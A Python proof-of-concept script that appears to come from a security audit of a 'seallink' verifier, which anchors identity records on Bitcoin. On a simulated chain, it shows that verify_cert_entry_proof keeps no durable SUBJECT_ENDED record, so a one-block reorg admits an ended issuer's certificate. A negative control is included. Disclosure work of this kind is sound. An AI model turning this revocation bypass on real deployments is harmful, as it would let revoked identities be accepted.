#!/usr/bin/env python3
"""
PoC for XM-NEW1 (Class I — Confirmed White-Box Cross-Module Impl Exploit on bff37882, HIGH):
`verify_cert_entry_proof` permanently suppresses `verify_set_entry` closure persistence
(`_persist_closures=False` at `tools/seallink_verifier.py:18326`), enabling 1-block reorg
resurrection of ended issuer origins (`SUBJECT_ENDED`).

Demonstrates on unmodified commit bff37882 (strict Draft 2020-12 jsonschema enabled):
  1. Origin-certified Alice publishes an authentic `seallink-statement/1` (signed by Alice's live
     `link.grant`) committed inside her on-chain `sets.certs` Merkle tree via `seallink-cert-entry/1`.
  2. At block H (`ch_ended`), Alice's bound origin is ended via confirmed `0x09(seallink-end/1)`.
     Calling `verify_cert_entry_proof(cert_proof, st_env, ch_ended, journal=j, origin_bundle=ob_ended)`
     returns `REFUSE("SUBJECT_ENDED")` — YET persists ZERO closures to `j` (`j.closures == {}`, `j.pos == 0`)
     because `verify_cert_entry_proof` calls `verify_set_entry(..., _persist_closures=False)` and returns
     immediately at L18329 before `verify_statement` ever runs!
  3. After a 1-block reorg (`ch_reorged`) drops the `0x09(end)` tx:
     Calling `verify_cert_entry_proof(cert_proof, st_env, ch_reorged, journal=j, origin_bundle=ob_live)`
     **ADMITS** the ended subject's cert entry (`verdict == "ADMIT"`), violating SPEC-06 §6 monotonic
     revocation/ending persistence!
  4. Negative control: Calling `verify_statement(st_env, ch_ended, journal=j_nc, origin_bundle=ob_ended)`
     directly on the exact same statement & ended chain DOES persist durable `SUBJECT_ENDED` into
     `j_nc.closures` (len == 1), and after the identical 1-block reorg `verify_statement` STILL
     refuses `SUBJECT_ENDED`!
"""
from __future__ import annotations

import copy
import sys
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be available"

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(f"poc-xm-new1:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-xm-new1:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": {"kind": "key", "pk": pk33},
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
    }


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS_MAIN,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], *, first_h: int = 748000, upd_h: int = 749000) -> None:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h)
    for u in rec["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"][name] = rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> int:
    ch_live = _make_chain()
    now = ch_live["now"]
    k_reg_o, k_reg_c = _kp("reg-o"), _kp("reg-c")
    k_o, k_g, k_peer = _kp("alice-o"), _kp("alice-g"), _kp("peer-o")
    k_bs, k_ss = _kp("alice-bseal"), _kp("alice-sseal")

    reg_reg = {"txid": _h32("reg-reg"), "vout": 0}
    reg_role_pin = {"name": "id/reg", "owner_policy": k_reg_o["owner_pol"], "registration": reg_reg, "role_policy": {"m": 1, "pks": [k_reg_c["xonly"]]}}
    alice_reg = {"txid": _h32("alice-reg"), "vout": 0}
    alice_pin = {"name": "id/alice", "owner_policy": k_o["owner_pol"], "registration": alice_reg}
    peer_pin = {"name": "id/peer", "owner_policy": k_peer["owner_pol"], "registration": {"txid": _h32("peer-reg"), "vout": 0}}

    _add_name(ch_live, "id/reg", reg_reg, k_reg_o["owner_pol"], {"link": {"cred": k_reg_c["xonly"]}}, first_h=747500, upd_h=747600)

    bseal_tx, sseal_tx = _h32("orig-bseal"), _h32("orig-sseal")
    _add_tx(ch_live, bseal_tx, 747900, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch_live, sseal_tx, 747900, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})

    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/alice", "intended_owner_policy": k_o["owner_pol"]},
        "genesis": GENESIS_MAIN,
        "issuer": reg_role_pin,
        "name_recovery": {"mode": "none"},
        "network": "main",
        "origin_class": "person",
        "request_sha256": _h32("alice-orig-req"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": k_o["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [k_reg_c["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = _h32("orig-atx")
    _add_tx(ch_live, orig_atx, 748000, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    nb_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS_MAIN,
        "name": "id/alice",
        "network": "main",
        "origin_id": oid,
        "owner_policy": k_o["owner_pol"],
        "registration": alice_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    nb_atx = _h32("nb-atx")
    ch_live["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = nb_atx
    _add_tx(
        ch_live, nb_atx, 748100, {},
        inputs=[_w_input(ch_live, bseal_tx, 0, k_bs)],
        opreturn_hex=sl.encode_opreturn(0x0C, sl.object_id(nb_obj), reg_txid_hex=alice_reg["txid"], reg_vout=alice_reg["vout"]).hex(),
    )

    st_p = {
        "genesis": GENESIS_MAIN,
        "issuer": alice_pin,
        "network": "main",
        "not_after": now + 3600,
        "not_before": now - 60,
        "seq": 1,
        "statement_kind": "identity-link",
        "subject": {"peer": peer_pin, "relation": "contact"},
        "type": "seallink-statement/1",
    }
    st_env = sl.sign_envelope(st_p, [k_g["sk"]])
    cert_entry = {
        "network": "main",
        "owner": "id/alice",
        "salt": _h32("ce-salt"),
        "seq": 1,
        "statement_content_addr": sl.content_addr(st_env),
        "statement_id": sl.object_id(st_p),
        "statement_kind": "identity-link",
        "type": "seallink-cert-entry/1",
    }
    ce_root, ce_pfs = sl.build_salted_set_merkle([cert_entry], depth=20, mask_seed=b"\x71" * 32)
    ce_head = {"merkle_root": ce_root, "network": "main", "owner": "id/alice", "seq": 1, "set_kind": "certs", "type": "seallink-set-head/1"}
    cert_proof = {"entry": cert_entry, "head": ce_head, "proof": ce_pfs[sl.signing_digest(cert_entry).hex()]}
    alice_man = {"network": "main", "owner": "id/alice", "seq": 1, "sets": {"certs": {"seq": 1, "sha256": sl.content_addr(ce_head)}}, "type": "seallink-manifest/1"}
    _add_name(ch_live, "id/alice", alice_reg, k_o["owner_pol"], {"link": {"grant": k_g["xonly"], "origin": oid}, "m": {"h": sl.content_addr(alice_man), "s": 1}}, first_h=748050, upd_h=749000)

    # End Alice's origin at block 750000
    end_p = {
        "basis_sha256": _h32("end-basis"),
        "genesis": GENESIS_MAIN,
        "issued_at": ch_live["block_times"]["750000"],
        "issuer": reg_role_pin,
        "network": "main",
        "origin_id": oid,
        "reason": "dissolution",
        "status_prev_outpoint": {"txid": sseal_tx, "vout": 0},
        "type": "seallink-end/1",
    }
    end_env = sl.sign_envelope(end_p, [k_reg_c["sk"]])
    end_tx = _h32("orig-end-tx")
    ch_ended = copy.deepcopy(ch_live)
    ch_ended["txs"][sseal_tx]["outputs"]["0"]["spent_by_txid"] = end_tx
    _add_tx(ch_ended, end_tx, 750000, {}, inputs=[_w_input(ch_ended, sseal_tx, 0, k_ss)], opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex())

    ob_live = {"name_binding": nb_obj, "name_binding_txid": nb_atx, "origin": orig_env, "origin_anchor_txid": orig_atx}
    ob_ended = {**ob_live, "end_record": end_env}

    v = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        require_jsonschema=True,
        trusted_origin_issuer_pins=[{"name": "id/reg", "registration": reg_reg}],
    )

    # POSITIVE EXPLOIT: verify_cert_entry_proof observes SUBJECT_ENDED on ch_ended -> writes 0 closures ->
    # 1-block reorg (ch_live) RESURRECTS and ADMITS the ended subject's cert entry!
    j_vuln = sv.FencedJournal(_h32("j-vuln-end"), chain_scope=("main", GENESIS_MAIN), enabled_modules={"core"})
    r1 = v.verify_cert_entry_proof(cert_proof, st_env, _clean_ch(ch_ended), owner_manifest=alice_man, journal=j_vuln, origin_bundle=ob_ended)
    assert r1.verdict == "REFUSE" and r1.refusal_code == "SUBJECT_ENDED", r1
    assert len(j_vuln.closures) == 0 and j_vuln.pos == 0, f"Expected 0 closures due to _persist_closures=False, got {j_vuln.closures}"

    r2 = v.verify_cert_entry_proof(cert_proof, st_env, _clean_ch(ch_live), owner_manifest=alice_man, journal=j_vuln, origin_bundle=ob_live)
    assert r2.verdict == "ADMIT", f"Expected SUBJECT_ENDED 1-block reorg resurrection ADMIT, got {r2}"

    print(
        "[PASS] POSITIVE EXPLOIT (XM-NEW1): verify_cert_entry_proof observed SUBJECT_ENDED with 0 journal "
        "closures persisted (_persist_closures=False at L18326), then ADMITTED the ended subject after a 1-block reorg!"
    )

    # NEGATIVE CONTROL: Direct verify_statement on the identical statement & ended chain DOES persist durable
    # SUBJECT_ENDED (len(closures)==1) and continues refusing SUBJECT_ENDED after the identical 1-block reorg!
    j_nc = sv.FencedJournal(_h32("j-nc-end"), chain_scope=("main", GENESIS_MAIN), enabled_modules={"core"})
    r_nc1 = v.verify_statement(st_env, _clean_ch(ch_ended), journal=j_nc, origin_bundle=ob_ended)
    assert r_nc1.verdict == "REFUSE" and r_nc1.refusal_code == "SUBJECT_ENDED" and len(j_nc.closures) == 1, (r_nc1, j_nc.closures)
    r_nc2 = v.verify_statement(st_env, _clean_ch(ch_live), journal=j_nc, origin_bundle=ob_live)
    assert r_nc2.verdict == "REFUSE" and r_nc2.refusal_code == "SUBJECT_ENDED", r_nc2
    print(
        "[PASS] NEGATIVE CONTROL (XM-NEW1): Direct verify_statement persisted durable SUBJECT_ENDED closure "
        "(len(closures)==1) and continued refusing SUBJECT_ENDED after the identical 1-block reorg."
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
